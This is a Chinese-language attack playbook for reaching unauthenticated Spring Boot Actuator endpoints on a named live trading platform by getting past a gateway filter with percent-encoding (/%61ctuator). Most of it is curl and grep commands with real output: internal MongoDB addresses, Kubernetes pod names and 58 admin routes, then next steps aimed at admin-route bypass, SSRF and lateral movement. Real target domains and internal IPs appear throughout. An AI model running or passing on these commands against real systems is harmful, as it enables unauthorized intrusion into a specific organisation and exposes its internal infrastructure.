# Spring Boot Actuator /actuator/prometheus 未鉴权（%61 编码绕过边缘过滤）
## 情报价值：内网 MongoDB 拓扑 + K8s pod 名 + 全量业务/后台 URI 清单

适用：Spring Boot + Micrometer（management.endpoints.web.exposure.include 含 prometheus，
或 management.endpoints.web.base-path 挂在应用前缀下）、前面有自研网关/WAF 对 "actuator"
字面串做拦截。实测样例：白标合约交易平台，服务前缀 /futures/fapi/market。
（示例域名与内网地址均为实测目标的原始回显，复用时替换成自己的 TARGET。）

## 1. 原理
- 边缘/网关过滤：String uri = request.getRequestURI(); if (uri.contains("actuator")) reject(400);
  —— 只看**原始、未解码**的请求行。
- Spring MVC 路由：按**解码后**的 path 匹配，/%61ctuator 解码即 /actuator。
- 两边对编码处理不一致 => 任一字符单次百分号编码即可绕过；注意只做单次编码。

## 2. 复现步骤（TARGET / PFX 自行替换）

### 2.1 基线：确认字面路径被拦
```bash
TARGET=megabit.vip
PFX=/futures/fapi/market
curl -sS --path-as-is -o /dev/null -w '%{http_code} %{size_download}\n' \
  "https://$TARGET$PFX/actuator/prometheus"
# => 400 0        （Content-Length 0、无 body，典型边缘过滤）
```

### 2.2 编码绕过 + 读 actuator 索引
```bash
curl -sS --path-as-is -H 'User-Agent: Mozilla/5.0' \
  "https://$TARGET$PFX/%61ctuator/" | head -c 800
# => 200, Content-Type: application/vnd.spring-boot.actuator.v3+json
#    {"_links":{"self":{"href":"http://10.100.161.211/%61ctuator"},
#               "health":{...},"prometheus":{...}}}
# 索引里的 href 直接自述内网地址（此处为 pod IP），可用于确认后端网段。
```
注意：索引里的 href 会保留编码后的字面量，属正常现象。

### 2.3 拉全量 Prometheus 指标
```bash
curl -sS --path-as-is -H 'User-Agent: Mozilla/5.0' \
  "https://$TARGET$PFX/%61ctuator/prometheus" -o prom.txt
wc -c prom.txt      # 实测 195624 字节
head -3 prom.txt    # # HELP / # TYPE 开头，text/plain;version=0.0.4
```

### 2.4 挖内网拓扑
```bash
grep -oE 'server_address="[^"]+"' prom.txt | sort -u
#   server_address="10.100.164.66:27017"
#   server_address="10.100.169.96:27017"
#   server_address="10.100.173.195:27017"      <= 三个 MongoDB 副本集成员
grep -oE 'cluster_id="[^"]+"' prom.txt | sort -u
#   cluster_id="6acf2c25c5d94b47ef37876e"
grep -oE 'pod="[^"]+"' prom.txt | sort -u
#   pod="tiger-biz-tiger-biz-quotation-64ff99d964-z2tdr"
grep -oE 'namespace="[^"]+"' prom.txt | sort -u
#   namespace="default"
grep -oE '(application|app)="[^"]+"' prom.txt | sort -u
```
只要有 mongodb_driver_* / lettuce_* / redis_* / db_* 一类的连接池指标，就能拿到下游地址：
这类指标把后端拓扑（IPv4:port + 集群 id + K8s 标签）当成 label 暴露，等于免费内网测绘。

### 2.5 挖全量路由（最值钱的一段）
```bash
grep -oE 'uri="[^"]+"' prom.txt | sort -u > uris.txt
wc -l uris.txt                                       # 实测 100 条
grep -oE 'uri="/admin/[^"]*"' prom.txt | sort -u | tee admin_uris.txt | wc -l   # 实测 58 条
cat admin_uris.txt
#   /admin/web/deposit/createWithdraw
#   /admin/authRecord/addUserKyc
#   /admin/channel/resettingPassword
#   /admin/symbol/tradeSwitch
#   /admin/internal/user/collection/userIds
#   ...
```
http_server_requests_seconds_count{uri="..."} 的 uri 标签来自**真实请求**，
所以它比静态 api-docs 更贴近生产实际：出现即说明该路由在生产被打过、且参数与鉴权路径已存在。
对 /admin/* 清单按动作语义分类（读列表/改状态/发币/改密/导出），
再配合同族条目的「/admin → /%61dmin 单字符编码绕过」做定向打点。

### 2.6 多入口域确认同一后端
同平台白标站群常有多个前端域共享一套后端。换 Host 打同路径：
```bash
for h in megabit.vip www.mg250.net; do
  curl -sS --path-as-is -H 'User-Agent: Mozilla/5.0' \
    "https://$h$PFX/%61ctuator/prometheus" -o "prom_$h.txt"
  printf '%s ' "$h"; wc -c < "prom_$h.txt"
done
# 实测：195624 / 195630，pod 与 MongoDB 地址完全一致 => 同一后端同一构建
```
字节数与拓扑一致即可判定同后端，后续任选入口推进，也避免被单域封禁卡死。

## 3. 判据汇总
| 现象 | 结论 |
|---|---|
| 字面 /actuator/prometheus → 400 + Content-Length 0 | 边缘按字面串拦，值得做编码绕过 |
| /%61ctuator/ → 200 + actuator.v3+json + _links | actuator 索引未鉴权，绕过成立 |
| /%61ctuator/prometheus → 200 + text/plain;version=0.0.4 | 全量指标泄露 |
| /%61ctuator/zzz → 404 + 极短 body | 证明是真实路由，不是 SPA/兜底页 |
| 200 + 几万字节 HTML | 该前缀下无此应用（兜底），换前缀/换域 |
| 索引 200 但 prometheus 404/401 | 该构建只开了 health，转 api-docs 路线 |

## 4. 常见失败原因（按顺序排查）
1) 客户端归一化：python-requests / 浏览器 / 某些代理会把 %61 还原成 a，
   回显仍是 400。必须 curl --path-as-is，或裸 socket 发原始请求行，并抓包确认。
2) 双编码 %2561 / %252F：目标不做二次解码 => 404。只做单次编码。
3) 编码字符选错：必须编码路径中真实存在的字面量本身（%61ctuator / %61dmin），
   %41CTUATOR（只改大小写）不改变字符串，过滤器照样命中。
4) 走错前缀：白标平台按业务分前缀（/futures/fapi/<svc>、/futures/dapi/<svc>、
   /pro/p/…）。前缀错误时后端根本不路由到该应用。前缀来源：前端 bundle 里的 apiBase、
   抓包里的 XHR path、或 v3/api-docs 的 servers 字段。
5) 只试一个入口域就判死：同后端多前端域构建可能不同，换域复测。

## 5. 面上矩阵（1) 成立后再跑，省时间）
```bash
for e in env beans configprops mappings heapdump threaddump loggers metrics jolokia; do
  printf '%-12s ' "$e"
  curl -sS --path-as-is -o /dev/null -w '%{http_code} %{size_download}\n' \
    "https://$TARGET$PFX/%61ctuator/$e"
done
```
实测该族：env/heapdump 等未开（404/401），只有 health + prometheus。
prometheus 单独就足够，不必死磕 heapdump。

## 6. 后续利用衔接（本条只是信息泄露）
- MongoDB 地址 + cluster_id => 内网拓扑、副本集识别，为 SSRF / 内网横向定目标；
  不要假定这些端口公网可达。
- 58 条 /admin/* URI => 用同族「%61 编码绕过 admin 前缀黑名单」条目逐条打，
  按报错文案补齐 tenantId / startTime / endTime / userIds 等参数。
- 服务名/pod 名 => 判断该服务在 K8s 里的角色与规模，评估同命名空间其它服务的暴露面。
- 若同族还有 springdoc v3/api-docs 未授权，两者交叉：api-docs 给参数 schema，
  prometheus 给“生产真实路由”，合并后打点命中率最高。
